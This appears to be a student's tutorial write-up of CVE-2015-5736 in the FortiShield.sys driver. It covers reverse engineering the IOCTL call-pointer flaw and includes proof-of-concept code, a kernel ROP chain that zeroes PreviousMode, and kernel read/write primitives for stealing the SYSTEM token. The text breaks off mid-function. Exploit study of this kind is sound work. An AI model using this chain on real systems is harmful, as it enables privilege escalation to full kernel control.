# FortiShield.sys: CVE-2015-5736 Full Documentation

Quick Disclamers for this one : 

- I am still a student and I am learning. Mistakes are possible
- **Hard coded addresses. Your address is 90% different unless you are using the same windows 10 build.**
- The reason behind this blog is because I haven't seen a blog the explain in a decent way where the vulnerability resides. It not as simple as Capcom.sys or most vulnerabilities, You need to trigger something before your "shellcode" executes (which depends on what you have as input).

---

## 0x00. Background information



To start off, this one is the most interesting one I've seen yet, because it takes input from a user and moves it into a global variable. And after some instructions, it CALLS THE VARIABLE. 
In other words, whatever you have at that address executes. But there is one catch that I struggled with, which was recognizing that this is a system minifilter driver. And to trigger whatever you have in your IOCTL, there is a kernel routine that needs to be executed first through a windows API that triggers that routine, then it executes your IOCTL stuff and calls it later. Very weird stuff right there when it comes to an EndPoint protection software.

So, without getting into further details (for now, more on everything later), triggering the vuln is very easy once you know how to trigger it (Through IRP_MJ_SET_INFORMATION), once that's done, we will basically just create a stack frame and our rop will start from there, then we steal the System token and achieve privilege escalation.

---

## 0x01. Driver Analysis

The driver will be provided in this repo for you to reverse engineer on your own if you want to follow. Opening the driver, we will first navigate to the "DriverEntry" function :

<img width="1540" height="651" alt="image" src="https://github.com/user-attachments/assets/96ed47d6-823b-4a5b-bef1-d987d20a8237" />

Looking into more funcitons, we will find that there is another function called "sub_13E50", This is "FxDriverEntry" if we had symbols. I will be renaming it to that.

We find the driver name (which we will use to create a handle) :

```cpp
  Object = nullptr;
  byte_1C658 = 0;
  RtlInitUnicodeString(&DestinationString, SourceString: L"\\Device\\FortiShield");
  RtlInitUnicodeString(DestinationString: &SymbolicLinkName, SourceString: L"\\DosDevices\\FortiShield");
```

That was the driver name "\\\\.\\FortiShield" for our CreateFileA API. looking further below, we see this line :

```cpp
      KeInitializeEvent(Event: &stru_1C670.Event, Type: SynchronizationEvent, State: 0);
      memset64(DriverObject->MajorFunction, (unsigned __int64)sub_140FC, 0x1Cu); //  sub_140FC is our IOCTL function if we look int it
```

All this found in our newly named FxDriverEntry :

<img width="1346" height="666" alt="image" src="https://github.com/user-attachments/assets/6df48fb8-d318-494d-a939-9176e3c626fd" />

Now, let's go into our IOCTL function called "sub_140FC" : 

<img width="1424" height="723" alt="image" src="https://github.com/user-attachments/assets/0d3725f6-9a47-4f87-93f0-2223d77f5938" />

Whenever you see alot of branches in driver like this, it almost always indicates if statements **for IOCTL codes**. 

I am going to cheat a little here since trying every IOCTL code in a blog is going to be not so useful, understanding IOCTL codes is not really in the scope of this blog, I would recommend looking at my [Capcom.sys](https://github.com/00xAuto/Capcom.sys-Full-Documentation) blog, where I tried to explain everything I could explain about the path to administrator also explaining some kernel driver functions. 

Feel free to have a look for your self into each IOCTL code and where it takes you.

the IOCTL code I will be targetting is 0x220028. You will find it immediatly once you scroll down from the main block :

<img width="1352" height="721" alt="image" src="https://github.com/user-attachments/assets/2cc04eb5-fd4d-4222-a9b0-df363a95713a" />

So, assuming our IOCTL will match, we will jump to the next block according to the instruction (jnz) meaning "jump if not zero":

<img width="1016" height="453" alt="image" src="https://github.com/user-attachments/assets/04e5a2c3-ea89-424c-9644-739ae034f94e" />

If our IOCTL matches, the return value is zero. So we will not follow that line, and rather the line that will not jump to that function, in that case being the red line :

<img width="1237" height="563" alt="image" src="https://github.com/user-attachments/assets/0ab949a1-6ae7-47d8-b27f-0257eac08ddd" />

This in windbg will move on to the next block, because if the return value is zero, we will get a status code. (we will see later what gets moved into rbp).

<img width="544" height="353" alt="image" src="https://github.com/user-attachments/assets/7d5c566c-1e55-4c2b-b65d-065a26e7b9cb" />

here is the status code if it was to jump :

<img width="259" height="136" alt="image" src="https://github.com/user-attachments/assets/1f2bf3e1-d22e-4091-948a-d482ca90c397" />

So we will take the alternative option, which is the red line :

<img width="908" height="479" alt="image" src="https://github.com/user-attachments/assets/161d7a08-a6aa-41ea-8604-60314d8229ae" />

This is a comparsion that occurs that will probably be a comparison of the sizes of our input or output (we will also see this in a moment with windbg).
As you already know by now, It will jump if not zero to a status code.

So we will meet the requirement and set the size (if it was even the size parameter) and assume we match by taking the alternative path :

<img width="527" height="257" alt="image" src="https://github.com/user-attachments/assets/a3bac9a6-9826-40dd-a690-48c3da7412fd" />

We have now reached the core function in this driver, which has the vulnerability.

RCX contains our input buffer, and it moves our input buffer into a global variable. 

Using our IDA powers, we will press on qword_1D150 (which is the global variable) and then press 'x' to see all the functions that has this variable used for whatever reason :

<img width="893" height="415" alt="image" src="https://github.com/user-attachments/assets/1a74582d-5197-45bf-b5c3-1cb530705daa" />

We see a "call cs:qword_1D150". This is very interesting, since it basically means that we can pass any pointer and execute our shellcode (or whatever we have prepared for the driver).

Now that we have the primitive, let's try and analyze what happens when we run it and then debug it.

We will need 2 main APIs for this small script. First one will be creating a handle to the driver, in which we will use to send buffer through the IOCTL code via the API: DeviceIoControl.

From here, we will just create a variable that will hold 0x41s and see how it deals with it.

The code for now will look like this :

```cpp
#include <windows.h>
#include <psapi.h>
#include <fileapi.h>
#include <ioapiset.h>

#define IOCTL_CODE 0x220028

int main (){
	HANDLE hDev = CreateFileA(
		"\\\\.\\FortiShield",
		GENERIC_READ | GENERIC_WRITE,
		0,
		NULL,
		OPEN_ALWAYS,
		FILE_ATTRIBUTE_NORMAL,
		NULL
	);

	DWORD64 buffer = 0x4141414141414141;
	DWORD64 oBuffer = 0x4242434344444545;	
	DWORD cb = 0;
	BOOL hResult = DeviceIoControl(
		hDev,
		IOCTL_CODE,
		&buffer,
		8,
		&oBuffer,
		8,
		&cb,
		NULL
	);	
	
}
```

I will be sending pointers to my variables which will lead to the 0x41s, etc.

When compile this and run it, we will the most satisfying (sometimes the most annoying) feature in windows, the BSOD (Blue Screen Of Death):

<img width="930" height="521" alt="image" src="https://github.com/user-attachments/assets/79f63d97-7903-474f-a6fc-9175b2e160fb" />

Let's see what's actually happening by debugging the driver while our input is being provided :

set a breakpoint at FortiShield+45c6 (which is the offset to the IOCTL code check) by running the following :

```
bp FortiShield+45c6
; we will be using t and p, p to avoid jumping into unecessary functions, and t to jump into functions (or calls) when needed.
```

Running the binary after setting the breakpoint, we see that it stops at the IOCTL code check. According to our analysis above, we should eventually see a call to "KeAcquireSpinLockRaiseToDpc" eventually, which indicates we reached our vulnerable block :

<img width="695" height="267" alt="image" src="https://github.com/user-attachments/assets/f367f9a1-1352-4684-88cd-b3d1759fd520" />

We will now start stepping through instructions :

<img width="687" height="220" alt="image" src="https://github.com/user-attachments/assets/7f3699f0-1c80-4452-8045-56fdd0695d9e" />

This is a block we saw in IDA as shown below : 

<img width="713" height="385" alt="image" src="https://github.com/user-attachments/assets/c8303c74-2d5c-450f-aa4d-3415c11aa515" />

we are moving the value of the address rdx+18 is pointing to into rbp, and that address contains our 0x41s as shown below (an image also will be attached to clarify):

```
1: kd> dd rdx+18
ffff8685`106e6c48  16218f00 ffff8685 0eb386f0 ffff8685
ffff8685`106e6c58  0eb386f0 ffff8685 00000000 00000000
ffff8685`106e6c68  00000000 00000000 01010001 06000000
ffff8685`106e6c78  bfb3fc40 00000052 00000000 00000000
ffff8685`106e6c88  00000000 00000000 00000000 00000000
ffff8685`106e6c98  00000000 00000000 bfb3fcf8 00000052
ffff8685`106e6ca8  00000000 00000000 00000000 00000000
ffff8685`106e6cb8  00000000 00000000 00000000 00000000
1: kd> dq rdx+18
ffff8685`106e6c48  ffff8685`16218f00 ffff8685`0eb386f0
ffff8685`106e6c58  ffff8685`0eb386f0 00000000`00000000
ffff8685`106e6c68  00000000`00000000 06000000`01010001
ffff8685`106e6c78  00000052`bfb3fc40 00000000`00000000
ffff8685`106e6c88  00000000`00000000 00000000`00000000
ffff8685`106e6c98  00000000`00000000 00000052`bfb3fcf8
ffff8685`106e6ca8  00000000`00000000 00000000`00000000
ffff8685`106e6cb8  00000000`00000000 00000000`00000000
1: kd> dqs ffff8685`16218f00
ffff8685`16218f00  41414141`41414141
ffff8685`16218f08  00007df4`fa780004
ffff8685`16218f10  00007df4`fab57fff
ffff8685`16218f18  005f0052`00450053
ffff8685`16218f20  004b004f`00520042
ffff8685`16218f28  0045002e`00520045
ffff8685`16218f30  0046002d`00450058
ffff8685`16218f38  00330043`00350037
ffff8685`16218f40  002e0041`00000002
ffff8685`16218f48  00000074`00660070
ffff8685`16218f50  20706349`02068b00
ffff8685`16218f58  ffffc389`df5bd920
ffff8685`16218f60  00000000`00000000
ffff8685`16218f68  ffff8685`160e1a58
ffff8685`16218f70  ffff8685`117e8204
ffff8685`16218f78  00000000`00000000
1: kd> p
FortiShield+0x45d2:
fffff801`06fd45d2 493bed          cmp     rbp,r13
0: kd> r rbp
rbp=ffff868516218f00
0: kd> dqs rbp 
ffff8685`16218f00  41414141`41414141
ffff8685`16218f08  00007df4`fa780004
```

<img width="653" height="739" alt="image" src="https://github.com/user-attachments/assets/3a092a26-800f-46b1-9277-fdd3d69a86a3" />


Then, after stepping over, we will see that r13 is empty, making the condition not equal zero, so no jump will occur to the return code.

<img width="712" height="477" alt="image" src="https://github.com/user-attachments/assets/6cf68ce0-6d91-468b-9087-889430259794" />


So now, we go to the function that will compare the integer 8 to the value stored in "rdi+0x10", which should be 0x8, as in the size of our input buffer (since the third parameter being the input buffer was passed, the fourth parameter is up next being the size of input buffer).

So it will not follow the jump since the return value will equal, and the jump requires a non zero result : 

<img width="676" height="119" alt="image" src="https://github.com/user-attachments/assets/d02ccfd8-fc7c-458e-8e76-a995394fbfb7" />

We are now at the vulnerable block, the one below from IDA :

<img width="602" height="244" alt="image" src="https://github.com/user-attachments/assets/5b5c185d-9900-495a-9a16-649af82b84d8" />

I will be stepping over the call, moving the next instruction being moving the value in the address of rbp into rcx :

<img width="839" height="479" alt="image" src="https://github.com/user-attachments/assets/33d6fbc8-7bb2-4046-89a3-c454e748de2d" />

Now, I will set another breakpoint at the call rdx function, which actually calls the variable qword_1D150, which stores these 0x41s :

```
bp FortiShield+26f0
```

How do I know this ?

Using our IDA powers, we will press on qword_1D150 (which is the global variable) and then press 'x' to see all the functions that has this variable used for whatever reason :

<img width="893" height="415" alt="image" src="https://github.com/user-attachments/assets/1a74582d-5197-45bf-b5c3-1cb530705daa" />

from this section, which I copied and pasted again. Then press on call rdx, and break right before it :

<img width="468" height="173" alt="image" src="https://github.com/user-attachments/assets/4ed4c9cc-2a70-4ec2-a224-cb4d6d8d997e" />

What will happen now is that 0x4141414141414141 will be called. As everyone reading this knows (hopefully), this is not a valid address, leading to an access violation as we will see after pressing 't' in the windbg cli :

<img width="888" height="317" alt="image" src="https://github.com/user-attachments/assets/b7f59426-b560-49b3-9fc1-ad4f1775ae48" />

<img width="950" height="473" alt="image" src="https://github.com/user-attachments/assets/340c7387-bb97-4118-ab06-510aa200d0ea" />

Now, the BSOD here is stating "SYSTEM SERVICE EXCEPTION", but what does this actually mean ?

This happens when an error happens while Windows code transitions from non privileged user mode into privileged kernel mode. Now as you already realized after writing this that we wrote an invalid address that is being called, now the issue with this is that it is stored in kernel memory, kernel memory is critical memory and it not going to free itself. But this is not the main point. This is the Tip of the Iceberg.

Let's go back to IDA and add something new to our methodology. As part of reverse engineering a driver, we must always look into the imports table.

Looking at it, we see a set of "Flt" methods/functions. The most interesting one being "FtlRegisterFilter", you can find the MSDN documentation [here](https://learn.microsoft.com/sv-se/windows-hardware/drivers/ddi/fltkernel/nf-fltkernel-fltregisterfilter). But basically, if we find a way to any IRPs specifically in the Registertion parameter, we can confirm that the driver we are dealing with is a [**minifilter driver**](https://learn.microsoft.com/en-us/windows-hardware/drivers/ifs/about-file-system-filter-drivers). 

But what is a minifilter driver ?

A minifilter driver is a modern Windows kernel driver that intercepts, inspects, or modifies file system operations (like opening, reading, writing, or deleting files) by registering with the Microsoft Filter Manager (fltmgr.sys). And this driver is where all the "Flt" functions/methods come from.

Since this driver is supposed to below to an Endpoint protection software, it would make sense on why it is the way it is.

Here is the part from MSDN that is most important :

<img width="865" height="472" alt="image" src="https://github.com/user-attachments/assets/3b96a946-bf6b-4e59-aecb-2b5b97076747" />

Moving forward, this means that the driver will not be triggering your call because you sent the buffer, rather because an external process opened, edited or maybe moved a file somewhere else that triggered this. The driver will not be able execute properly if you didn't call an API yourself. 

Going back to IDA, we will need to look for the IRP Major code that will execute (if there is any), if we do find one, we need to find the correct APIs that will trigger it, hence leading to a correct trigger of our code.

Let's now open the "FtlRegisterFilter" function from the left pane (or you could double click and then press x on the function and double click on where it's being used)

<img width="1795" height="665" alt="image" src="https://github.com/user-attachments/assets/bb8bb0c9-dfe0-46ac-9f63-cd87ee9b9974" />


What interests us here is the REGISTERATION parameter, since from it, we will find a path to know what IRP major code is being used for our function (or any function in general). So we will double click on Registeration and you should see this:

<img width="1110" height="216" alt="image" src="https://github.com/user-attachments/assets/99e6a5d8-afd9-49e6-adb9-c6808514f3f0" />

What you are looking is [this right here](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/fltkernel/ns-fltkernel-_flt_registration), it's basically a struct.

Now, if we look at the documentation, the only thing we are looking for is OPERATION_REGISTERATION, which is the 5th parameter in the struct, so if look, we will be looking at this :

```
Registration    FLT_REGISTRATION <58h, 200h, 0, offset unk_1A190, offset unk_1A0D0 <---- This is the offset we should look at
```

Now, we see this :

<img width="1101" height="620" alt="image" src="https://github.com/user-attachments/assets/39abff53-ad88-4da3-87d1-e3d1359fc027" />

This is the start of usage of the major code functions. Now, at what offsets are the IRP_MJ* functions at ?

If we look at the `wdm.h` found in `C:\Program Files (x86)\Windows Kits\10\Include\10.0.26100.0\km\wdm.h`, we will see the following 

<img width="1132" height="791" alt="image" src="https://github.com/user-attachments/assets/b6ffdfb1-11b4-427c-b422-b5e322582746" />

```
#define IRP_MJ_CREATE                   0x00
#define IRP_MJ_CREATE_NAMED_PIPE        0x01
#define IRP_MJ_CLOSE                    0x02
#define IRP_MJ_READ                     0x03
#define IRP_MJ_WRITE                    0x04
#define IRP_MJ_QUERY_INFORMATION        0x05
#define IRP_MJ_SET_INFORMATION          0x06
#define IRP_MJ_QUERY_EA                 0x07
#define IRP_MJ_SET_EA                   0x08
#define IRP_MJ_FLUSH_BUFFERS            0x09
#define IRP_MJ_QUERY_VOLUME_INFORMATION 0x0a
#define IRP_MJ_SET_VOLUME_INFORMATION   0x0b
#define IRP_MJ_DIRECTORY_CONTROL        0x0c
#define IRP_MJ_FILE_SYSTEM_CONTROL      0x0d
#define IRP_MJ_DEVICE_CONTROL           0x0e
#define IRP_MJ_INTERNAL_DEVICE_CONTROL  0x0f
#define IRP_MJ_SHUTDOWN                 0x10
#define IRP_MJ_LOCK_CONTROL             0x11
#define IRP_MJ_CLEANUP                  0x12
#define IRP_MJ_CREATE_MAILSLOT          0x13
#define IRP_MJ_QUERY_SECURITY           0x14
#define IRP_MJ_SET_SECURITY             0x15
#define IRP_MJ_POWER                    0x16
#define IRP_MJ_SYSTEM_CONTROL           0x17
#define IRP_MJ_DEVICE_CHANGE            0x18
#define IRP_MJ_QUERY_QUOTA              0x19
#define IRP_MJ_SET_QUOTA                0x1a
#define IRP_MJ_PNP                      0x1b
#define IRP_MJ_PNP_POWER                IRP_MJ_PNP      // Obsolete....
#define IRP_MJ_MAXIMUM_FUNCTION         0x1b
```
wdm.h is a header file for most kernel driver, commonly used. WDM stands "Windows Driver Model".

If we look closely to the offsets above and what we have in IDA, we will see that we have 3 options and they are: 0x4 which is "IRP_MJ_WRITE", 0x6 which is "IRP_MJ_SET_INFORMATION", and 0x2 which is "IRP_MJ_CLOSE".

If we look at this :

```
.rdata:000000000001A0D0 unk_1A0D0       db    0                 ; DATA XREF: .rdata:Registration↓o <-- Start
.rdata:000000000001A0D1                 db    0
.rdata:000000000001A0D2                 db    0
.rdata:000000000001A0D3                 db    0
.rdata:000000000001A0D4                 db    3
.rdata:000000000001A0D5                 db    0
.rdata:000000000001A0D6                 db    0
.rdata:000000000001A0D7                 db    0
.rdata:000000000001A0D8                 dq offset sub_12034
.rdata:000000000001A0E0                 dq offset sub_12370
.rdata:000000000001A0E8                 align 10h 													<-- Finish
.rdata:000000000001A0F0                 db    4						< -- Start of IRP_MJ_WRITE
.rdata:000000000001A0F1                 db    0
.rdata:000000000001A0F2                 db    0
.rdata:000000000001A0F3                 db    0
.rdata:000000000001A0F4                 db    1
.rdata:000000000001A0F5                 db    0
.rdata:000000000001A0F6                 db    0
.rdata:000000000001A0F7                 db    0
.rdata:000000000001A0F8                 dq offset sub_12508
.rdata:000000000001A100                 dq offset sub_12728
.rdata:000000000001A108                 align 10h					<-- End of IRP_MJ_WRITE
.rdata:000000000001A110                 db    6						<-- Start of IRP_MJ_SET_INFORMATION
.rdata:000000000001A111                 db    0
.rdata:000000000001A112                 db    0
.rdata:000000000001A113                 db    0
.rdata:000000000001A114                 db    1
.rdata:000000000001A115                 db    0
.rdata:000000000001A116                 db    0
.rdata:000000000001A117                 db    0
.rdata:000000000001A118                 dq offset sub_12A34 		<-- PreOperation
.rdata:000000000001A120                 dq offset sub_12E08			<-- PostOperation, and this is the function that has the call to rdx
```

Now that we know that IRP_MJ_SET_INFORMATION should be triggered, we should note that there specific APIs that trigger each specific major function. For our case and after some searching, "MoveFileExA" will do the job.

Here is the plan. We will create 2 test.txt files with different names just to move one file over the other, which will trigger this, hence leading to another BSOD. Why are we doing this ? We are just trying to be independent. We really on our own exploit to do everything rather than rely on another process to trigger the specific action.


When it comes to the "SYSTEM SERVICE EXCEPTION" BSOD though, we notice the our input buffer is 8 bytes, first 2 bytes being 4141, this is invalid by the CPU and is rejected at the syntax level, but using something like `0x0000414141414141`, the CPU actually goes looking in the page tables, if it finds nothing mapped there, so it's a page fault but you're at DISPATCH_LEVEL where faults can't be handled, so it blue screens.


After some tweaks, this is what we have so far :

```cpp
#include <windows.h>
#include <psapi.h>
#include <fileapi.h>
#include <ioapiset.h>

#define IOCTL_CODE 0x220028

int main (){
	HANDLE hDev = CreateFileA(
		"\\\\.\\FortiShield",
		GENERIC_READ | GENERIC_WRITE,
		0,
		NULL,
		OPEN_ALWAYS,
		FILE_ATTRIBUTE_NORMAL,
		NULL
	);

	HANDLE hFile = CreateFileA("test.txt", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
	CloseHandle(hFile);
	DWORD64 buffer = 0x0000414141414141;
	DWORD64 oBuffer = 0x0000434344444545;	
	DWORD cb = 0;
	BOOL hResult = DeviceIoControl(
		hDev,
		IOCTL_CODE,
		&buffer,
		8,
		&oBuffer,
		8,
		&cb,
		NULL
	);	
	for(int i  = 0; i < 200; i++){
		MoveFileExA("test.txt", "test2.txt",MOVEFILE_REPLACE_EXISTING);
	}
	
}
```

Now, if we run the code, we get a BSOD :

<img width="960" height="482" alt="image" src="https://github.com/user-attachments/assets/089293cb-4d83-43b4-86d2-8800b42efa69" />

Nice, now what ?


Before we move on, I need to note something important that I think should be mentioned now
We can start with ROP.

---

## 0x02. Getting your foot dirty in the kernel

Since we are trying to get system shell via "Previous Mode", we need to first understand what even is that to begin with.

Previous Mode is a parameter in the KTHREAD structure, if we take a look at it in windbg, we will find PreviousMode as a parameter, but before I do that, what do it do? 

The parameter is really simple. It has 2 options, usermode or kernel mode. 0 == kernel mode, and 1 == usermode.
So if the parameter is set to zero, this means that this specific thread structure originated from kernel mode.

If we can modify the PreviousMode of any process we own (or usermode processes in general) to 0, we can call the NtWriteVirtualMemory or ReadProcessMemory functions to get the kernel memory RW primitives.

Let's take a look at the KTHREAD structure before we move on with demonstrating it in code :

<img width="901" height="876" alt="image" src="https://github.com/user-attachments/assets/f143ada7-161f-48d0-b7b3-2940126d069c" />

It's at offset 0x232 from the base of the KTHREAD, which means if we find the correct gadgets, we can corrupt it and get a system shell easily from there. I find [this](https://hackyboiz.github.io/2025/01/12/l0ch/bypassing-kernel-mitigation-part2/en/) blog to be good for reading and understanding it further.
For now though, the only way I found to flip that PreviousMode bit is to use ROP.

## 0x03. The ROP chain

I will try my best to explain this clearly, but don't expect much out of it. Here is how it will look like at the end (note that for the ROP part only, it's going to be supported by AI, since explaining ROP is not easy for my case atleast) :

```cpp
	PDWORD64 fakeStack = (PDWORD64)VirtualAlloc((LPVOID)0x82FF0000, 0x18000,
		MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
	if (!fakeStack) {
		printf("[-] VirtualAlloc for fake stack failed: %d\n", GetLastError());
		return 1;
	}
	memset(fakeStack, 0, 0x18000);
	fakeStack = (PDWORD64)0x83000000;

	DWORD idx = 0;
	//fakeStack[idx++] = (DWORD64)nt + 0xf64c0;        // KeRaiseIrqlToDpcLevel (or your first gadget)
	fakeStack[idx++] = (DWORD64)nt + 0x19080C;  // [0]  pop rax; ret
	fakeStack[idx++] = (DWORD64)nt + 0x19080C;  // [1]  value for rax (addr of pop rax; ret)
	fakeStack[idx++] = (DWORD64)nt + 0x1900E1;  // [2]  mov rcx, rsi; call rax  : RCX = RSI
	fakeStack[idx++] = (DWORD64)nt + 0x511054;  // [3]  mov rax, rcx; ret       : RAX = RSI
	fakeStack[idx++] = (DWORD64)nt + 0x0BAA1C;  // [4]  pop rcx; ret
	fakeStack[idx++] = 0x28;            // [5]  offset to subtract
	fakeStack[idx++] = (DWORD64)nt + 0x58720C;  // [6]  sub rax, rcx; ret       : RAX = RSI - 0x28

	fakeStack[idx++] = (DWORD64)nt + 0x0BAA1C;  // [7]  pop rcx; ret
	fakeStack[idx++] = (DWORD64)fs + 0x2F73;    // [8]  new return address (past both calls)
	fakeStack[idx++] = (DWORD64)nt + 0x006C6B;  // [9]  mov [rax], rcx; ret    : patch kernel stack
	fakeStack[idx++] = (DWORD64)nt + 0x0BAA1C;  // [10] pop rcx; ret
	fakeStack[idx++] = 0x830000B0;     // [11] &fakeStack[22] (= 0x83000000 + 22*8)
	fakeStack[idx++] = (DWORD64)nt + 0x23B94B;  // [12] mov [rcx], rax; ret   : fakeStack[22] = kernel RSP
	fakeStack[idx++] = (DWORD64)nt + 0x19080C;  // [13] pop rax; ret
	fakeStack[idx++] = 0;               // [14] NULL value
	fakeStack[idx++] = (DWORD64)nt + 0x0BAA1C;  // [15] pop rcx; ret
	fakeStack[idx++] = (DWORD64)fs + 0x0D150;   // [16] &qword_1D150
	fakeStack[idx++] = (DWORD64)nt + 0x23B94B;  // [17] mov [rcx], rax; ret   : qword_1D150 = 0

	fakeStack[idx++] = (DWORD64)nt + 0x19080C;  // [18] pop rax; ret
	fakeStack[idx++] = (DWORD64)kThread + KTHREAD_PREVMODE; // [19] &PreviousMode
	fakeStack[idx++] = (DWORD64)nt + 0x825ED;   // [20] mov byte [rax], 0; ret : PreviousMode = 0
	fakeStack[idx++] = (DWORD64)nt + 0x3454A0;  // [21] pop rsp; ret

	PDWORD64 InputBuffer = PDWORD64(VirtualAlloc(0, 0x1000, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE));
	memset(InputBuffer, 0, 0x1000); 
	InputBuffer[0] = (DWORD64)nt+0x306696; // The address being called with the "&" | We will now attempt to create ROP and use previous mode to get a System shell (supposedly)

	BOOL triggerIOCTL = DeviceIoControl(hDevice, IoControlCode, (LPVOID)InputBuffer, InputBufferLength, (LPVOID)&OutputBuffer, OutputBufferLength, &lpBytesReturned, NULL);
```


**Why ROP ?**

We have call rdx in kernel context. Why not just point it at shellcode ?

Three reasons:

- SMEP blocks execution of usermode pages from ring 0. Our buffer lives in usermode, the CPU refuses to run it.
- No argument control. Right before call rdx, the driver does lea rcx, [rdi+12h]. RCX is fixed, we don't control it.
- We don't own RSP. It sits on the kernel stack, we can't put gadgets there.

So we pivot RSP to a usermode buffer we control and chain kernel gadgets from there.

Running rp++ against ntoskrnl.exe we find:

```
nt+0x306696: mov esp, 83000000h; ret
```

The address 0x83000000 is baked into the gadget itself, we don't choose it. So our buffer must cover that exact address:

```
VirtualAlloc((LPVOID)0x82FF0000, 0x18000, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
```

We plant the pivot via IOCTL, then MoveFileExA fires the PostOp, call rdx hits the pivot, and RSP moves to 0x83000000. We are now on our fakestack.

**Phase 1: Capture Kernel RSP**

The kernel stack is frozen with the return address on top but we lost the pointer to it after the pivot. RSI still points near it. We verified the offset in WinDbg:

```
1: kd> ? rsi - @rsp
Evaluate expression: 32 = 0x20
```

call rdx pushed 8 bytes before the pivot, so: kernel RSP = RSI - 0x20 - 0x08 = RSI - 0x28

No clean mov rax, rsi; ret exists on this build so we route through RCX:

```cpp
fakeStack[0] = nt + 0x19080C;  // pop rax; ret
fakeStack[1] = nt + 0x19080C;  // loads itself into rax
fakeStack[2] = nt + 0x1900E1;  // mov rcx, rsi; call rax  -> RCX = RSI
fakeStack[3] = nt + 0x511054;  // mov rax, rcx; ret        -> RAX = RSI
fakeStack[4] = nt + 0x0BAA1C;  // pop rcx; ret
fakeStack[5] = 0x28;
fakeStack[6] = nt + 0x58720C;  // sub rax, rcx; ret        -> RAX = kernel RSP
```

Slots 0 and 1 are identical on purpose. Slot 0 runs first and loads the address of pop rax; ret into RAX. Slot 2 does call rax, which calls pop rax; ret, eats the pushed return address, then rets to slot 3 which moves RCX into RAX. Four gadgets to move one register because nothing cleaner existed.
RAX = kernel RSP

**Phase 2: Patch the Return Address**

The PostOp calls through our pointer twice. When we return to the kernel stack execution hits the second call. We overwrite the return address to skip past both:
```
cpp
fakeStack[7] = nt + 0x0BAA1C;  // pop rcx; ret
fakeStack[8] = fs + 0x2F73;    // address past both calls
fakeStack[9] = nt + 0x006C6B;  // mov [rax], rcx; ret  -> patches kernel stack
```

Result: return address on kernel stack now points past both call sites

**Phase 3: Stash Kernel RSP**

RAX gets overwritten by the next phases. We save kernel RSP into slot 22, which the chain never executes, only reads at the end:

```cpp
fakeStack[10] = nt + 0x0BAA1C;  // pop rcx; ret
fakeStack[11] = 0x830000B0;      // address of fakeStack[22]
fakeStack[12] = nt + 0x23B94B;  // mov [rcx], rax; ret  -> fakeStack[22] = kernel RSP
```
the result is that kernel RSP saved at fakeStack[22]

**Phase 4: Disarming the Driver**

If qword_1D150 still holds our pivot after the chain returns, any future file rename re-triggers it. We NULL it:

```cpp
fakeStack[13] = nt + 0x19080C;  // pop rax; ret
fakeStack[14] = 0;
fakeStack[15] = nt + 0x0BAA1C;  // pop rcx; ret
fakeStack[16] = fs + 0x0D150;   // address of qword_1D150
fakeStack[17] = nt + 0x23B94B;  // mov [rcx], rax; ret  -> qword_1D150 = 0
```

**Phase 5: Flip PreviousMode**

The whole point of everything above. Flipping the bit :

```cpp
fakeStack[18] = nt + 0x19080C;              // pop rax; ret
fakeStack[19] = (DWORD64)kThread + 0x232;  // address of PreviousMode
fakeStack[20] = nt + 0x825ED;              // mov byte [rax], 0; ret
```

**Phase 6: Restore RSP and Return**

```cpp
fakeStack[21] = nt + 0x3454A0;  // pop rsp; ret
// fakeStack[22] = kernel RSP, written at runtime by Phase 3
```

pop rsp loads the stashed kernel RSP. ret pops the patched return address at FortiShield+0x2F73. PostOp finishes, FLTMGR gets control back, MoveFileExA returns. No BSOD.

Now that we are done with the ROP, we can now start writing our read and write primitives such that we can do our token stealing via a data-only attack. It's going to be almost the same as the HEVD WWW vuln I wrote [here](https://github.com/00xAuto/HEVD-Write-What-Where/blob/main/poc.cpp)

## 0x04. Authority.

We will first write our read and write primitives, then steal the system token from the "SYSTEM" process at PID number 4.

```cpp
QWORD kRead(QWORD addr) {
    QWORD val = 0;
    ReadProcessMemory(GetCurrentProcess(), (PVOID)addr, &val, 8, NULL);
    /*BOOL ReadProcessMemory(
	  [in]  HANDLE  hProcess,
	  [in]  LPCVOID lpBaseAddress,
	  [out] LPVOID  lpBuffer,
	  [in]  SIZE_T  nSize,
	  [out] SIZE_T  *lpNumberOfBytesRead
	);*/
    return val;
}

//write function

void kWrite(QWORD addr, QWORD val) {
    _NtWriteVirtualMemory NtWVM = (_NtWriteVirtualMemory)
        GetProcAddress(GetModuleHandleA("ntdll"), "NtWriteVirtualMemory");
    NtWVM(GetCurrentProcess(), (PVOID)addr, &val, 8, NULL);
}
```

Where NtWriteVirtualMemory is actually an undocumented API, and can be found [here](https://undocumented.ntinternals.net/index.html?page=UserMode%2FUndocumented%20Functions%2FMemory%20Management%2FVirtual%20Memory%2FNtWriteVirtualMemory.html). 

This API is very similar to how WriteProcess memeory found [here](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-writeprocessmemory) works. Which basically writes memory into the specified process/location you are providing it.

As for ReadProcessMemory, it is fully documented [here](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-readprocessmemory).

Then we create the function that find the System PID which will help us get the System token when we overwrite ours :

```cpp
QWORD getSystemEProcess() { 
    _NtQuerySystemInformation NtQSI = (_NtQuerySystemInformation)
        GetProcAddress(GetModuleHandleA("ntdll"), "NtQuerySystemInformation");
    ULONG sz = 1 << 21;
    HANDLE_TABLE* tbl = (HANDLE_TABLE*)HeapAlloc(GetProcessHeap(), 0, sz);
    NtQSI(SYSTEM_HANDLE_INFO, tbl, sz, NULL);
    return (QWORD)tbl->Handles[0].Object;
}
```

Then, we need to get our KTHREAD base, which will help our ROP work, since we have 1 variable which was a placeholder, being the "kThread" at fakeStack[19]. The following function will get the base of the current KTHREAD process, then from the ROP, we will corrupt the bit. Here is the function below :

```cpp
PVOID GetkThread() {
    HANDLE hMe = OpenThread(THREAD_QUERY_INFORMATION, FALSE, GetCurrentThreadId());
    _NtQuerySystemInformation NtQSI = (_NtQuerySystemInformation)
        GetProcAddress(GetModuleHandleA("ntdll"), "NtQuerySystemInformation");

    ULONG sz = 1 << 20;
    HANDLE_TABLE* tbl = (HANDLE_TABLE*)malloc(sz);
    while (NtQSI(SYSTEM_HANDLE_INFO, tbl, sz, NULL) == (NTSTATUS)0xC0000004L)
